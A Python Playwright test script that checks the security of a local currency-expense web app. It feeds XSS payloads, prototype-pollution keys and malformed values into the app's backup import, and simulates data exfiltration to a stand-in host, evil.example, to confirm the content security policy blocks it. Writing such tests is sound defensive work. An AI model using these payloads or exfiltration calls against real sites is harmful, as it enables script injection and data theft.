import pathlib
DIST=str(pathlib.Path(__file__).resolve().parent.parent/'dist')
import subprocess,time,json
from playwright.sync_api import sync_playwright
srv=subprocess.Popen(['python3','-m','http.server','8129','-d',DIST],stderr=subprocess.DEVNULL,stdout=subprocess.DEVNULL);time.sleep(1)
X='<img src=x onerror="window.pwn=1"><script>window.pwn=1</script>"\'>'
base=dict(id='a1',at=1,type='out',cur='CNY',amt=100,rate=5,thb=500,cat='อื่นๆ',note=X,date='2026-12-27')
evil=[base,{**base,'id':'"><img src=x onerror=pwn=1>'},{**base,'id':'b','type':'constructor'},{**base,'id':'c','type':'__proto__'},{**base,'id':'d','date':'2026-02-31'},{**base,'id':'e','rate':'<b>'},{**base,'id':'f','cat':X},{**base,'id':'g','amt':1e300},None,5]
try:
  with sync_playwright() as p:
    b=p.chromium.launch(channel='chrome')
    c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Shanghai',service_workers='block',accept_downloads=True,permissions=['clipboard-read','clipboard-write'])
    reqs=[];c.on('request',lambda r:reqs.append((r.method,r.url,r.post_data)))
    c.route('**/api.frankfurter.dev/**',lambda r:r.fulfill(json=[{'date':X,'quote':'THB','rate':5}] if '/rates' in r.request.url else {'rate':9999},headers={'access-control-allow-origin':'*'}))
    c.route('**/open.er-api.com/**',lambda r:r.fulfill(json={'rates':{'THB':5}},headers={'access-control-allow-origin':'*'}))
    g=c.new_page();log=[];g.on('console',lambda m:log.append(m.text));g.on('pageerror',lambda e:print('PAGEERR',e));g.goto('http://localhost:8129/');g.wait_for_timeout(500)
    print('CSP noise on normal load:',[l for l in log if 'Content Security' in l]);print('absurd rate 9999 rejected ->',g.inner_text('#rateT'))
    g.click('#openSet');g.fill('#impT',json.dumps({'items':evil,'cycle':{'pay':{'date':'2026-01-01','day':None},'anchor':{'date':X,'at':1,'thb':1}}}));g.click('#imp');g.wait_for_timeout(300);print('evil restore:',g.inner_text('#setM'))
    print('script ran?',g.evaluate('window.pwn'),'| imgs injected:',g.locator('#list img').count())
    # double tap
    g.click('#closeS');g.click('#addOut');g.fill('#amount','7');n=g.locator('.it').count();g.evaluate("()=>{const f=document.getElementById('form');f.requestSubmit();f.requestSubmit();f.requestSubmit()}");g.wait_for_timeout(300);print('triple submit adds',g.evaluate("new Promise(r=>{const q=indexedDB.open('money');q.onsuccess=()=>{const a=q.result.transaction('items').objectStore('items').getAll();a.onsuccess=()=>r(a.result.filter(x=>x.amt===700).length)}})"))
    # encrypted backup
    g.click('#openSet');g.fill('#bkP','short');g.click('#file');print(g.inner_text('#setM'));g.fill('#bkP','รหัสลับ-12345')
    with g.expect_download() as d:g.click('#file')
    t=open(d.value.path()).read();print('file locked:',t[:40],'| note readable:','onerror' in t or 'items' in t,'|',g.inner_text('#setM'))
    g.click('#copy');g.wait_for_timeout(1500);print('copy:',g.inner_text('#setM'),'| clipboard locked:','"enc"' in g.evaluate('navigator.clipboard.readText()'))
    g.click('#closeS');print('password cleared:',g.input_value('#bkP')=='')
    c2=b.new_context(timezone_id='Asia/Shanghai',service_workers='block');h=c2.new_page();h.on('pageerror',lambda e:print('PAGEERR',e));h.goto('http://localhost:8129/');h.click('#openSet')
    for pw in('','wrongpass99','รหัสลับ-12345'):h.fill('#bkP',pw);h.fill('#impT',t);h.click('#imp');h.wait_for_timeout(1800);print('restore pw',repr(pw),'->',h.inner_text('#setM'))
    # exfil / inline attempts, as if an attacker got script in
    print('exfil fetch:',g.evaluate("fetch('https://evil.example/?d=1').then(()=>'SENT',()=>'blocked')"),'| inline script:',g.evaluate("()=>{const s=document.createElement('script');s.textContent='window.pw2=1';document.body.append(s);return window.pw2?'RAN':'blocked'}"),'| img:',g.evaluate("new Promise(r=>{const i=new Image;i.onerror=()=>r('blocked');i.onload=()=>r('SENT');i.src='https://evil.example/x.png'})"))
    out=[r for r in reqs if 'localhost' not in r[1] and not r[1].startswith(('blob:','data:'))];print('outside requests:',sorted(set((m,u.split('from=')[0],d) for m,u,d in out)))
finally: srv.terminate()
